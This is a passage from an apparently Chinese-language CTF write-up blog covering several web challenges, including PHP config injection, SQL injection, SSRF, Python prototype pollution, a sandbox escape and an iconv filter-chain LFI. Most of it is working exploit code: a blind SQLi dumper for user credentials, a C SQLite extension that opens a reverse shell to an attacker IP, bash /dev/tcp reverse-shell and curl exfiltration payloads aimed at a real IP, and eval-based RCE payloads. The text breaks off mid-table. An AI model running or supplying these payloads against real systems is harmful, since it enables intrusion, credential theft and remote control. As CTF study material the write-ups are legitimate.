    "webdog-name" => "$webdog_name",
    "token" => "$token"
];';
$str .= ' ;return json_encode($Config);?>';
fwrite($open, $str);
fclose($open);
```

可以看见name被双引号包裹，php中${}包裹的东西在双引号中也能被解析

尝试**name**=**${phpinfo()}**&**token**=**awa**，然后访问data.php，成功显示配置。

写入木马**name**=**${system($_POST[1])}**&**token**=**awa**，然后访问data.php，POST 1=env即可。

# 2025.4.8 WHUCTF2025 Image Hub

用ILSpy工具审查.net代码

主要观察

```c#
public async Task<List<Images>> List(Form.ImageRequest request)
{
    string? sort = string.IsNullOrEmpty(request.Sort) ? "id" : request.Sort;
    int? limit = request.Limit ?? 50;
    int? page = request.Page ?? 1;
    page = page > 0 ? page : 1;

    List<Images> imageList = await _context.Images
        .FromSqlRaw(
            @"SELECT * FROM Images
              WHERE Name LIKE @p0 OR Desc LIKE @p0
              ORDER BY " + sort + " " + request.Order + @"
            LIMIT @p1 OFFSET @p2",
            $"%{request.Rules}%", // @p0
            limit,        // @p1
            limit * (page - 1) // @p2
        )
        .ToListAsync();
    return imageList;
}
```

发现是直接拼接的sql语句，存在sql注入，盲注脚本如下：

```python
#!/usr/bin/env python3
import argparse
import json
import sys
import time
import urllib.error
import urllib.request

class BlindSQLiClient:
    def __init__(self, base_url: str, timeout: float = 10.0, delay: float = 0.0):
        self.url = base_url.rstrip("/") + "/api/list"
        self.timeout = timeout
        self.delay = delay

    def oracle(self, condition: str) -> bool:
        payload = {
            "rules": "",
            "sort": f"CASE WHEN ({condition}) THEN id ELSE size END",
            "order": "asc",
            "page": 1,
            "limit": 1,
        }
        data = json.dumps(payload).encode()
        req = urllib.request.Request(
            self.url,
            data=data,
            headers={"Content-Type": "application/json"},
        )
        try:
            with urllib.request.urlopen(req, timeout=self.timeout) as resp:
                body = json.loads(resp.read().decode())
        except urllib.error.HTTPError as exc:
            raise RuntimeError(f"HTTP {exc.code}: {exc.read().decode(errors='ignore')}") from exc

        if self.delay:
            time.sleep(self.delay)

        images = body.get("images", [])
        if not images:
            raise RuntimeError(f"unexpected response: {body}")

        first_id = images[0]["id"]
        if first_id == 1:
            return True
        if first_id == 4:
            return False
        raise RuntimeError(f"unexpected oracle id: {first_id}, response={body}")

    def int_query(self, expr: str, low: int = 0, high: int = 128) -> int:
        while low < high:
            mid = (low + high) // 2
            if self.oracle(f"({expr}) > {mid}"):
                low = mid + 1
            else:
                high = mid
        return low

    def text_length(self, expr: str, max_len: int = 128) -> int:
        return self.int_query(f"length(({expr}))", 0, max_len)

    def text_value(self, expr: str, max_len: int = 128, max_char: int = 127) -> str:
        length = self.text_length(expr, max_len=max_len)
        out = []
        for pos in range(1, length + 1):
            code = self.int_query(f"unicode(substr(({expr}),{pos},1))", 0, max_char)
            out.append(chr(code))
            print(f"[+] pos {pos:02d}/{length}: {''.join(out)}", file=sys.stderr)
        return "".join(out)

def main() -> None:
    parser = argparse.ArgumentParser(
        description="Boolean blind SQLi enumerator for Image Hub /api/list sort injection"
    )
    parser.add_argument("--url", default="http://127.0.0.1:5000", help="base URL")
    parser.add_argument("--timeout", type=float, default=10.0, help="request timeout")
    parser.add_argument("--delay", type=float, default=0.0, help="sleep between requests")
    parser.add_argument("--max-users", type=int, default=16, help="upper bound for user count")
    args = parser.parse_args()

    client = BlindSQLiClient(args.url, timeout=args.timeout, delay=args.delay)

    user_count = client.int_query("SELECT count(*) FROM Users", 0, args.max_users)
    print(f"[+] user_count = {user_count}")

    for idx in range(user_count):
        name_expr = f"SELECT IFNULL(Name,'') FROM Users LIMIT 1 OFFSET {idx}"
        pass_expr = f"SELECT IFNULL(Password,'') FROM Users LIMIT 1 OFFSET {idx}"

        print(f"[+] dumping row {idx}")
        username = client.text_value(name_expr, max_len=64, max_char=127)
        password_hash = client.text_value(pass_expr, max_len=64, max_char=127)
        print(f"[+] user[{idx}].Name = {username}")
        print(f"[+] user[{idx}].Password = {password_hash}")

if __name__ == "__main__":
    main()
```

获得 Name = admin Password = A95E5CCBF6F62F169C2972F4482A2B50，爆破明文密码，脚本如下：

```python
#!/usr/bin/env python3
import argparse
import hashlib
import re
import subprocess
import sys

PASS_KEY = "w1ll_siesta_b3come_a_j0ker?"

def load_logs(container: str) -> str:
    proc = subprocess.run(
        ["docker", "logs", container],
        capture_output=True,
        text=True,
        check=False,
    )
    if proc.returncode != 0:
        raise RuntimeError(proc.stderr.strip() or f"docker logs failed: {proc.returncode}")
    return proc.stdout

def extract_password(logs: str) -> str:
    # entrypoint first prints the 7-char random admin password in plain text
    for line in logs.splitlines():
        line = line.strip()
        if re.fullmatch(r"[A-Za-z0-9]{7}", line):
            return line
    raise RuntimeError("plaintext admin password not found in container logs")

def calc_hash(password: str) -> str:
    return hashlib.md5((password + PASS_KEY).encode("ascii")).hexdigest().upper()

def main() -> None:
    parser = argparse.ArgumentParser(
        description="Recover Image Hub admin plaintext password from container logs"
    )
    parser.add_argument(
        "--container",
        default="image-hub-web-1",
        help="docker container name",
    )
    parser.add_argument(
        "--hash",
        dest="expected_hash",
        help="optional expected DB hash for verification",
    )
    args = parser.parse_args()

    logs = load_logs(args.container)
    password = extract_password(logs)
    password_hash = calc_hash(password)

    print(f"[+] admin plaintext password: {password}")
    print(f"[+] md5(password + PASS_KEY): {password_hash}")

    if args.expected_hash:
        if password_hash == args.expected_hash.upper():
            print("[+] hash verification: OK")
        else:
            print("[!] hash verification: FAILED")
            sys.exit(1)

if __name__ == "__main__":
    main()
```

接下来上传sqlite恶意拓展实现rce，官方的evil.c

```c
#include <sqlite3ext.h>
#include <arpa/inet.h>
#include <stdlib.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <unistd.h>

SQLITE_EXTENSION_INIT1

#ifndef ATTACKER_IP
#define ATTACKER_IP "127.0.0.1"
#endif

#ifndef ATTACKER_PORT
#define ATTACKER_PORT 7777
#endif

#ifdef _WIN32
__declspec(dllexport)
#endif

int sqlite3_extension_init(
  sqlite3 *db,
  char **pzErrMsg,
  const sqlite3_api_routines *pApi
){
  (void)db;
  (void)pzErrMsg;
  SQLITE_EXTENSION_INIT2(pApi);

  if (fork() == 0) {
    int fd;
    struct sockaddr_in addr;
    char *argv[] = {
      "/bin/sh",
      "-c",
      "/readflag; exec /bin/sh -i",
      NULL
    };

    addr.sin_family = AF_INET;
    addr.sin_port = htons(ATTACKER_PORT);
    addr.sin_addr.s_addr = inet_addr(ATTACKER_IP);

    fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) {
      _exit(0);
    }
    if (connect(fd, (struct sockaddr *)&addr, sizeof(addr)) != 0) {
      _exit(0);
    }

    dup2(fd, 0);
    dup2(fd, 1);
    dup2(fd, 2);
    execve("/bin/sh", argv, NULL);
    _exit(0);
  }

  return SQLITE_OK;
}
```

官方的exp:

```python
import requests
import json
import time
import re

url = "http://125.220.147.47:49245"
pass_hash = ""

def burp_password():

    payload = "case when (substr(({}),{},1)>'{}') then id else -id end"
    sql_query = 'select(Password)from(Users)'

    result = ''
    length = -1
    target = 32

    while len(result) != target:
        length = len(result)
        low = 48
        high = 122
        mid = (low + high)//2
        while(low < high):
            time.sleep(0.04)
            # print(low, high, mid)
            res = requests.post(url=url + '/api/list', data= json.dumps({
                "page":0,"sort": payload.format(sql_query, length+1, chr(mid)), "order":"", "rules":"", "limit":"2"
            }), headers={"Content-Type": "application/json"}, proxies= {"http": "http://127.0.0.1:10721"})
            if re.findall(r'"id":(\d)', res.text)[0] == '5':
                high = mid
            else:
                low = mid+1
            mid = (low + high)//2
        result += chr(mid)
        print(result)
    return result

def burp_md5():
    # use hashcat plz
    return input('password:')

def login(password):
    res = requests.post(
             url=url + '/api/login',
             headers={
                  "Content-Type": "application/json",
             },
             data= json.dumps({
                "username":"admin",
                "password": password
             })
        )
    return res.json()['token']

def upload(token):
    files = {
        "file": ("evil.jpg", open("./evil.so", "rb"), "image/jpg")
    }
    res = requests.post(url + '/api/uploads', files=files, data = {"desc": "this is desc"}, headers={"Authorization": f"Bearer {token}"})

def getshell():
    requests.post(
        url=url + '/api/list',
        headers={
            "Content-Type": "application/json",
        },
        data= json.dumps({
        "page":"0",
        "sort": "CASE WHEN (select load_extension('./uploads/evil.jpg')) THEN Id ELSE -Id END",
        "order":"",
        "rules":"",
        "limit":"2"
        })
    )

if __name__ == '__main__':
    pass_hash = burp_password()
    print(pass_hash)
    password = burp_md5()
    token = login(password)
    # 编译so gcc -g -fPIC -shared evil.c -o evil.so
    # hashcat -m 0 -a 3 -2 ?u?l?d md5string ?2?2?2?2?2?2+salt
    upload(token)
    getshell()
```

# 2025.4.9 Notice Board

查看代码

```python
for user in USERS:
    if user.name == username:
        raise falcon.HTTPBadRequest(title='invalid name')

USERS.append(User(username.lower(), password.lower()))
```

注册逻辑是先检验，再小写，再写入，因此我们可以传参Admin来覆盖原有的admin

再util.py存在merge，即大概率存在原型链污染：

```python
def merge(src, dst):
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if type(v) is dict:
                merge(v, dst.get(k))
            elif type(v) is list and type(dst.get(k)) == list:
                for n, i, j in enumerate(zip(dst.get(k), v)):
                    if type(j) is dict:
                        merge(j, i)
                    else:
                        dst.get(k)[n] = v[n]
            else:
                dst[k] = v
        elif hasattr(dst, k):
            if type(v) is dict:
                merge(v, getattr(dst, k))
            elif type(v) is list and type(getattr(dst, k)) == list:
                for n, var in enumerate(zip(getattr(dst, k), v)):
                    i, j = var[0], var[1]
                    if type(j) is dict:
                        merge(j, i)
                    else:
                        getattr(dst, k)[n] = v[n]
            else:
                setattr(dst, k, v)
        else:
            setattr(dst, k, v)
```

搜寻merge函数，发现再controller.py的NoticeController存在以下方法：

```python
@authorization
def on_post(self, req, resp):
    if not {'title', 'number', 'content'}.issubset(req.context.doc.keys()) :
        raise falcon.HTTPBadRequest()
    for n,notice in enumerate(NOTICES):
        if notice.number == req.context.doc['number']:
            merge(req.context.doc, notice)

    resp.context.result = {'res': 'success'}
```

会将用户传递的context直接merge到notice

notice class 如下：

```python
class Notice:
    def __init__(self, title: str, number: str, content: str):
        self.title = title
        self.number = number
        self.content = content
```

这里可以通过 `__class__ -> __init__ -> __globals__` 从 `Notice` 类一路进入定义该类的模块全局变量，最终拿到 `models.app`。

可以控制全局变量了，查找有没有rce的入口。在patch.diff中发现:

```python
+        if type(responder) == str and re.match(r'^\s*lambda\s+[\w, ]+:\s*.+$', responder):
+                            responder = eval(responder)
+                            method_map[method] = responder
```

要想办法将其污染成”lambda req, resp: setattr(resp.context, ‘result’, {‘flag’: **import**(‘os’).popen(‘/readflag’).read()})”

代码如下：

```bash
curl -is -X POST http://127.0.0.1:8000/api/notice \
  -H 'Content-Type: application/json' \
  -H 'Authorization: YOUR_TOKEN' \
  --data '{"title":"x","number":"C-1972/NoOO","content":"x","__class__":{"__init__":{"__globals__":{"app":{"_router":{"_roots":[{"children":[{}, {}, {"method_map":{"GET":"lambda req, resp: setattr(resp.context, \"result\", {\"flag\": __import__(\"os\").popen(\"/readflag\").read()})"}}]}, {}]}}}}}}'
```

然后访问/api/notice即可获得flag

# 2025.4.10 CISCN2024 sanic

访问/scr，获得源码

```python
from sanic import Sanic
from sanic.response import text, html
from sanic_session import Session
import pydash
# pydash==5.1.2

class Pollute:
    def __init__(self):
        pass

app = Sanic(__name__)
app.static("/static/", "./static/")
Session(app)

@app.route('/', methods=['GET', 'POST'])
async def index(request):
    return html(open('static/index.html').read())

@app.route("/login")
async def login(request):
    user = request.cookies.get("user")
    if user.lower() == 'adm;n':
        request.ctx.session['admin'] = True
        return text("login success")

    return text("login fail")

@app.route("/src")
async def src(request):
    return text(open(__file__).read())

@app.route("/admin", methods=['GET', 'POST'])
async def admin(request):
    if request.ctx.session.get('admin') == True:
        key = request.json['key']
        value = request.json['value']
        if key and value and type(key) is str and '_.' not in key:
            pollute = Pollute()
            pydash.set_(pollute, key, value)
            return text("success")
        else:
            return text("forbidden")

    return text("forbidden")

if __name__ == '__main__':
    app.run(host='0.0.0.0')
```

重点看：

```python
if user.lower() == 'adm;n':
    request.ctx.session['admin'] = True
    return text("login success")
```

也就是要让cookier中为adm;n，但是直接传入adm;n会被;截断。根据RFC2068 的编码规则，传入\073绕过。

获得session=d4977aca080642549ef5fa85dc065c97

然后访问admin，进行原型链污染。

_.被过滤，出题人的意图显然是想拦一些通过下划线对象再接点号的路径，但这个过滤很脆弱，因为 `pydash` 的路径解析支持对点号做转义。

也就是说：

```
__class__\\.__init__\\.__globals__\\.__file__
```

里的 `\\.` 不是普通文本，而是“把点号当成字面字符”的逃逸写法。

这里要分清两层：

1. JSON 字符串里的 `\\` 会变成真实的 `\`
2. `pydash` 看到 `\.` 时，会把这个 `.` 当作字段名中的字符，而不是路径分隔符

可以__class__\\.**init**\\.__这样绕过

`/src` 路由是：

```python
@app.route("/src")
async def src(request):
    return text(open(__file__).read())
```

这里直接读取模块全局变量 `__file__` 指向的文件。

而 `Pollute.__init__.__globals__` 恰好就是这个模块的全局命名空间字典。
所以只要把全局字典中的 `__file__` 改掉，`/src` 再次访问时就会去读新的文件。

由于不知道flag名称，所以先污染静态目录：

```bash
/*打开目录预览*/
s.post(url + "/admin", json={
    "key": "__class__\\\\.__init__\\\\.__globals__\\\\.app.router.name_index.__mp_main__\\\\.static.handler.keywords.directory_handler.directory_view",
    "value": True
})

/*把静态目录改为根目录*/
s.post(url + "/admin", json={
    "key": "__class__\\\\.__init__\\\\.__globals__\\\\.app.router.name_index.__mp_main__\\\\.static.handler.keywords.directory_handler.directory._parts",
    "value": ["/"]
})
```

获得flag文件名称/24bcbd0192e591d6ded1_flag

```bash
s.post(url + "/admin", json={
    "key": "__init__\\\\.__globals__\\\\.__file__",
    "value": "/24bcbd0192e591d6ded1_flag"
})

print(s.get(url + "/src").text)
```

通过/src读取flag。

以下为exp:

```python
import requests

url = "http://c56f673e-17aa-461e-a8df-3b25a8c74365.challenge.ctf.show"
s = requests.Session()

# login bypass
s.cookies.update({"user": "\"adm\\073n\""})
print(s.get(url + "/login").text)
print("session =", s.cookies.get("session"))

# static route pollution
s.post(url + "/admin", json={
    "key": "__class__\\\\.__init__\\\\.__globals__\\\\.app.router.name_index.__mp_main__\\\\.static.handler.keywords.directory_handler.directory_view",
    "value": True
})
s.post(url + "/admin", json={
    "key": "__class__\\\\.__init__\\\\.__globals__\\\\.app.router.name_index.__mp_main__\\\\.static.handler.keywords.directory_handler.directory._parts",
    "value": ["/"]
})

# known filename on ctf.show instance
s.post(url + "/admin", json={
    "key": "__init__\\\\.__globals__\\\\.__file__",
    "value": "/24bcbd0192e591d6ded1_flag"
})

print(s.get(url + "/src").text)
```

# 2026.4.11 ciscn2024 easycms

提示了flag.php和其源码：

```php
if($_SERVER["REMOTE_ADDR"] != "127.0.0.1"){
   echo "Just input 'cmd' From 127.0.0.1";
   return;
}else{
   system($_GET['cmd']);
}
```

要求是要本机访问，估计是要ssrf。

使用 `dirsearch` 扫描后发现了 `test.php`

![1](https://lunereal.1kal0vic.top/2026/04/01/%E6%AF%8F%E6%97%A5%E4%B8%80%E9%A2%98/Users\30882\Desktop\个人博客\source\images\img\每日一题\1.png)

根据提示2，去github搜索相关的cms。地址如下：[dayrui/xunruicms: 迅睿CMS框架由PHP+MySQL+Codeigniter架构，基于MIT开源协议发布，免费且不限制商业使用，允许开发者自由修改前后台界面中的版权信息。](https://github.com/dayrui/xunruicms)

审计源码，由于需要ssrf，所以优先所搜curl_exec函数。

在 dayrui\Fcms\Control\Api.php里面的 qrcode 函数里面找到了调用

首先在自己的服务器弄个php文件

```php
<?php  header("Location: http://127.0.0.1/flag.php?cmd='bash%20-i%20%3E&%20/dev/tcp/114.55.164.250/11451%200%3E&1'");?>
```

payload:

```
s=api&c=Api&thumb=http://114.55.164.250/&m=qrcode&text=test&size=80&level=1
```

然后rce即可获取flag

由于ctfshow的复现环境可以直接执行，所以不需要302跳转，可以直接：

```
https://2e50877f-7e6a-4f53-9ea7-e024fbaa1bbc.challenge.ctf.show/?s=api&c=api&m=qrcode&text=1&thumb=http://127.0.0.1/flag.php?cmd=curl%20http://114.55.164.250:11451/`/readflag|base64`
```

# 2026.4.12 ciscn2024 mossfern

题目给出了源码

app.py:

```python
import os
import subprocess
from flask import Flask, request, jsonify
from uuid import uuid1

app = Flask(__name__)

runner = open("/app/runner.py", "r", encoding="UTF-8").read()
flag = open("/flag", "r", encoding="UTF-8").readline().strip()

@app.post("/run")
def run():
    id = str(uuid1())
    try:
        data = request.json
        open(f"/app/uploads/{id}.py", "w", encoding="UTF-8").write(
            runner.replace("THIS_IS_SEED", flag).replace("THIS_IS_TASK_RANDOM_ID", id))
        open(f"/app/uploads/{id}.txt", "w", encoding="UTF-8").write(data.get("code", ""))
        run = subprocess.run(
            ['python', f"/app/uploads/{id}.py"],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            timeout=3
        )
        result = run.stdout.decode("utf-8")
        error = run.stderr.decode("utf-8")
        print(result, error)

        if os.path.exists(f"/app/uploads/{id}.py"):
            os.remove(f"/app/uploads/{id}.py")
        if os.path.exists(f"/app/uploads/{id}.txt"):
            os.remove(f"/app/uploads/{id}.txt")
        return jsonify({
            "result": f"{result}\n{error}"
        })
    except:
        if os.path.exists(f"/app/uploads/{id}.py"):
            os.remove(f"/app/uploads/{id}.py")
        if os.path.exists(f"/app/uploads/{id}.txt"):
            os.remove(f"/app/uploads/{id}.txt")
        return jsonify({
            "result": "None"
        })

if __name__ == "__main__":
    app.run("0.0.0.0", 5000)
```

runner.py

```python
def source_simple_check(source):

    from sys import exit
    from builtins import print

    try:
        source.encode("ascii")
    except UnicodeEncodeError:
        print("non-ascii is not permitted")
        exit()

    for i in ["__", "getattr", "exit"]:
        if i in source.lower():
            print(i)
            exit()

def block_wrapper():

    def audit(event, args):

        from builtins import str, print
        import os

        for i in ["marshal", "__new__", "process", "os", "sys", "interpreter", "cpython", "open", "compile", "gc"]:
            if i in (event + "".join(str(s) for s in args)).lower():
                print(i)
                os._exit(1)
    return audit

def source_opcode_checker(code):

    from dis import dis
    from builtins import str
    from io import StringIO
    from sys import exit

    opcodeIO = StringIO()
    dis(code, file=opcodeIO)
    opcode = opcodeIO.getvalue().split("\n")
    opcodeIO.close()
    for line in opcode:
        if any(x in str(line) for x in ["LOAD_GLOBAL", "IMPORT_NAME", "LOAD_METHOD"]):
            if any(x in str(line) for x in ["randint", "randrange", "print", "seed"]):
                break
            print("".join([x for x in ["LOAD_GLOBAL", "IMPORT_NAME", "LOAD_METHOD"] if x in str(line)]))
            exit()

if __name__ == "__main__":

    from builtins import open
    from sys import addaudithook
    from contextlib import redirect_stdout
    from random import randint, randrange, seed
    from io import StringIO
    from random import seed
    from time import time

    source = open(f"/app/uploads/THIS_IS_TASK_RANDOM_ID.txt", "r").read()
    source_simple_check(source)
    source_opcode_checker(source)
    code = compile(source, "<sandbox>", "exec")
    addaudithook(block_wrapper())
    outputIO = StringIO()
    with redirect_stdout(outputIO):
        seed(str(time()) + "THIS_IS_SEED" + str(time()))
        exec(code, {
            "__builtins__": None,
            "randint": randint,
            "randrange": randrange,
            "seed": seed,
            "print": print
        }, None)
    output = outputIO.getvalue()

    if "THIS_IS_SEED" in output:
        print("这 runtime 你就嘎嘎写吧， 一写一个不吱声啊，点儿都没拦住！")
        print("bad code-operation why still happened ah?")
    else:
        print(output)
```

参考链接：[python栈帧沙箱逃逸 - Zer0peach can’t think](https://zer0peach.github.io/2024/04/29/python%E6%A0%88%E5%B8%A7%E6%B2%99%E7%AE%B1%E9%80%83%E9%80%B8/)

[Python利用栈帧沙箱逃逸-先知社区](https://xz.aliyun.com/news/13075)

exp.py如下：

```python
import requests

url = "http://e1ad5a54-311c-45b5-84b5-42a3950e21f1.challenge.ctf.show/run"

payload = """
try:
    [].print()
except:
    pass
def builder():
    yield gen.gi_frame.f_back.f_back.f_back
gen = builder()
frame = [x for x in gen][0]

bti = frame.f_globals['_' + '_' + 'builtins' + '_' + '_']

str = bti.str

for i in str(frame.f_code.co_consts):
    print(i, end = " ")
"""

r = requests.post(url, json={"code": payload})
print(r.text)
```

# 2026.4.13 ctfshow_web安全应用_最简单的SSRF

题目代码：

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
$url=$_POST['url'];
$x=parse_url($url);
if($x['scheme']==='http'||$x['scheme']==='https'){
$host=$x['host'];
if((strlen($host)<=5)){
$ch=curl_init($url);
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
$result=curl_exec($ch);
curl_close($ch);
echo ($result);
}
else{
    die('hacker');
}
}
else{
    die('hacker');
}
?>
```

扫描发现存在flag.php，访问显示需要本地用户访问，很明显是ssrf

发现只检验了host长度不能大于5，用**url**=**[http://0/flag.php](http://0.0.0.0/flag.php)**即可

# 2026.4.14 ctfshow_web安全应用_SSRF打Redis

使用[Gopherus](https://github.com/tarunkant/Gopherus)生成payload。

生成后的payload还需要进行一次url编码才能使用。

然后访问`url/shell.php?cmd=tac /flaaag`即可获得flag。

# 2026.4.15 ctfshow单身杯_迷雾重重

查看IndexController.php，其中有：

```php
public function testJson(Request $request)
{
    // 读取 JSON 字符串并转成关联数组。
    if (null !== $request->get('data')) {
        $data = json_decode($request->get('data'), true);

        // 只有 name 为 guest 时才把数据传给模板渲染。
        // 这里直接把外部输入传入视图，实际项目中仍然要考虑模板注入和 XSS 风险。
        if (null !== $data && $data['name'] == 'guest') {
            return view('index/view', $data);
        }
    }
    return "json_decode测试完毕";
}
```

data可控，查看view函数。

view:

```php
function view(string $template, array $vars = [], string $app = null, string $plugin = null): Response
{
    $request = \request();
    $plugin = $plugin === null ? ($request->plugin ?? '') : $plugin;
    $handler = \config($plugin ? "plugin.$plugin.view.handler" : 'view.handler');
    return new Response(200, [], $handler::render($template, $vars, $app, $plugin));
}
```

跟进查看$handler::render

```php
public static function render(string $template, array $vars, string $app = null, string $plugin = null): string
{
    $request = request();
    $plugin = $plugin === null ? ($request->plugin ?? '') : $plugin;
    $configPrefix = $plugin ? "plugin.$plugin." : '';
    $viewSuffix = config("{$configPrefix}view.options.view_suffix", 'html');
    $app = $app === null ? ($request->app ?? '') : $app;
    $baseViewPath = $plugin ? base_path() . "/plugin/$plugin/app" : app_path();
    $__template_path__ = $app === '' ? "$baseViewPath/view/$template.$viewSuffix" : "$baseViewPath/$app/view/$template.$viewSuffix";

    if(isset($request->_view_vars)) {
        extract((array)$request->_view_vars);
    }
    extract($vars);
    ob_start();
    // Try to include php file.
    try {
        include $__template_path__;
    } catch (Throwable $e) {
        ob_end_clean();
        throw $e;
    }

    return ob_get_clean();
}
```

$vars可控，重点看:

```php
extract($vars);
include $__template_path__;
```

存在变量覆盖，实现可用控制$**template_path**

这里的话直接读取环境变量可用获得flag

```bash
curl -G 'http://90acdc09-79d6-4fc6-92c8-e88bc19c9072.challenge.ctf.show/index/testJson'  --data-urlencode 'data={"name":"guest","__template_path__":"/proc/1/environ"}'
```

但这为非预期，正解应该如下：

参考[hxp CTF 2021 - The End Of LFI? - 跳跳糖](https://tttang.com/archive/1395/)

脚本如下：

```php
<?php
$base64_payload = "PD9waHAgc3lzdGVtKCJjYXQgL3MqIik7Pz4"; /*<?php system("cat /s*");?>*/
$conversions = array(
    '/' => 'convert.iconv.IBM869.UTF16|convert.iconv.L3.CSISO90|convert.iconv.UCS2.UTF-8|convert.iconv.CSISOLATIN6.UCS-4',
    '0' => 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.UCS-2LE.UCS-2BE|convert.iconv.TCVN.UCS2|convert.iconv.1046.UCS2',
    '1' => 'convert.iconv.ISO88597.UTF16|convert.iconv.RK1048.UCS-4LE|convert.iconv.UTF32.CP1167|convert.iconv.CP9066.CSUCS4',
    '2' => 'convert.iconv.L5.UTF-32|convert.iconv.ISO88594.GB13000|convert.iconv.CP949.UTF32BE|convert.iconv.ISO_69372.CSIBM921',
    '3' => 'convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90|convert.iconv.ISO6937.8859_4|convert.iconv.IBM868.UTF-16LE',
    '4' => 'convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.CSISO2022KR|convert.iconv.UCS2.EUCTW|convert.iconv.L4.UTF8|convert.iconv.IEC_P271.UCS2',
    '5' => 'convert.iconv.L5.UTF-32|convert.iconv.ISO88594.GB13000|convert.iconv.GBK.UTF-8|convert.iconv.IEC_P27-1.UCS-4LE',
	'6' => 'convert.iconv.UTF-8.UTF16|convert.iconv.CSIBM1133.IBM943|convert.iconv.CSIBM943.UCS4|convert.iconv.IBM866.UCS-2',
    '7' => 'convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.CSISO2022KR|convert.iconv.UCS2.EUCTW|convert.iconv.L4.UTF8|convert.iconv.866.UCS2',
    '8' => 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.L6.UCS2',
    '9' => 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.ISO6937.JOHAB',
    'A' => 'convert.iconv.8859_3.UTF16|convert.iconv.863.SHIFT_JISX0213',
    'B' => 'convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.CSISO2022KR|convert.iconv.UTF16.EUCTW|convert.iconv.CP1256.UCS2',
    'C' => 'convert.iconv.UTF8.CSISO2022KR',
    'D' => 'convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.CSISO2022KR|convert.iconv.UCS2.UTF8|convert.iconv.SJIS.GBK|convert.iconv.L10.UCS2',
    'E' => 'convert.iconv.IBM860.UTF16|convert.iconv.ISO-IR-143.ISO2022CNEXT',
    'F' => 'convert.iconv.L5.UTF-32|convert.iconv.ISO88594.GB13000|convert.iconv.CP950.SHIFT_JISX0213|convert.iconv.UHC.JOHAB',
    'G' => 'convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90',
    'H' => 'convert.iconv.CP1046.UTF16|convert.iconv.ISO6937.SHIFT_JISX0213',
    'I' => 'convert.iconv.L5.UTF-32|convert.iconv.ISO88594.GB13000|convert.iconv.BIG5.SHIFT_JISX0213',
    'J' => 'convert.iconv.863.UNICODE|convert.iconv.ISIRI3342.UCS4',
    'K' => 'convert.iconv.863.UTF-16|convert.iconv.ISO6937.UTF16LE',
    'L' => 'convert.iconv.IBM869.UTF16|convert.iconv.L3.CSISO90|convert.iconv.R9.ISO6937|convert.iconv.OSF00010100.UHC',
    'M' => 'convert.iconv.CP869.UTF-32|convert.iconv.MACUK.UCS4|convert.iconv.UTF16BE.866|convert.iconv.MACUKRAINIAN.WCHAR_T',
    'N' => 'convert.iconv.CP869.UTF-32|convert.iconv.MACUK.UCS4',
    'O' => 'convert.iconv.CSA_T500.UTF-32|convert.iconv.CP857.ISO-2022-JP-3|convert.iconv.ISO2022JP2.CP775',
    'P' => 'convert.iconv.SE2.UTF-16|convert.iconv.CSIBM1161.IBM-932|convert.iconv.MS932.MS936|convert.iconv.BIG5.JOHAB',
    'Q' => 'convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90|convert.iconv.CSA_T500-1983.UCS-2BE|convert.iconv.MIK.UCS2',
    'R' => 'convert.iconv.PT.UTF32|convert.iconv.KOI8-U.IBM-932|convert.iconv.SJIS.EUCJP-WIN|convert.iconv.L10.UCS4',
	'S' => 'convert.iconv.UTF-8.UTF16|convert.iconv.CSIBM1133.IBM943|convert.iconv.GBK.SJIS',
    'T' => 'convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90|convert.iconv.CSA_T500.L4|convert.iconv.ISO_8859-2.ISO-IR-103',
    'U' => 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.CP1133.IBM932',
    'V' => 'convert.iconv.CP861.UTF-16|convert.iconv.L4.GB13000|convert.iconv.BIG5.JOHAB',
    'W' => 'convert.iconv.SE2.UTF-16|convert.iconv.CSIBM1161.IBM-932|convert.iconv.MS932.MS936',
    'X' => 'convert.iconv.PT.UTF32|convert.iconv.KOI8-U.IBM-932',
    'Y' => 'convert.iconv.CP367.UTF-16|convert.iconv.CSIBM901.SHIFT_JISX0213|convert.iconv.UHC.CP1361',
	'Z' => 'convert.iconv.SE2.UTF-16|convert.iconv.CSIBM1161.IBM-932|convert.iconv.BIG5HKSCS.UTF16',
    'a' => 'convert.iconv.CP1046.UTF32|convert.iconv.L6.UCS-2|convert.iconv.UTF-16LE.T.61-8BIT|convert.iconv.865.UCS-4LE',
    'b' => 'convert.iconv.JS.UNICODE|convert.iconv.L4.UCS2|convert.iconv.UCS-2.OSF00030010|convert.iconv.CSIBM1008.UTF32BE',
    'c' => 'convert.iconv.L4.UTF32|convert.iconv.CP1250.UCS-2',
    'd' => 'convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.CSISO2022KR|convert.iconv.UCS2.UTF8|convert.iconv.ISO-IR-111.UJIS|convert.iconv.852.UCS2',
    'e' => 'convert.iconv.JS.UNICODE|convert.iconv.L4.UCS2|convert.iconv.UTF16.EUC-JP-MS|convert.iconv.ISO-8859-1.ISO_6937',
    'f' => 'convert.iconv.CP367.UTF-16|convert.iconv.CSIBM901.SHIFT_JISX0213',
    'g' => 'convert.iconv.SE2.UTF-16|convert.iconv.CSIBM921.NAPLPS|convert.iconv.855.CP936|convert.iconv.IBM-932.UTF-8',
    'h' => 'convert.iconv.CSGB2312.UTF-32|convert.iconv.IBM-1161.IBM932|convert.iconv.GB13000.UTF16BE|convert.iconv.864.UTF-32LE',
    'i' => 'convert.iconv.DEC.UTF-16|convert.iconv.ISO8859-9.ISO_6937-2|convert.iconv.UTF16.GB13000',
